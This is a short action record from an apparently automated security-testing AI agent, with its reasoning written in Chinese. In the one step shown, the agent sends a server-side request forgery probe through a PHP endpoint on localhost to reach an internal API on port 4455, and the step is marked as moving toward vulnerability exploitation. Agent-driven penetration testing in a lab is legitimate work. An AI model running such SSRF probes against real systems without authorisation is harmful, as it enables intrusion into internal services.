# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 通过SSRF探测内部API /sku_process的响应格式与参数要求

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察内部API对文件上传接口的响应","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"url=http://127.0.0.1:4455/sku_process","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"通过SSRF探测内部API /sku_process的响应格式与参数要求","identifier":"ssrf_sku_process_probe","next_movements":[{"id":"vuln_exploit","op":"doing"}]}
```

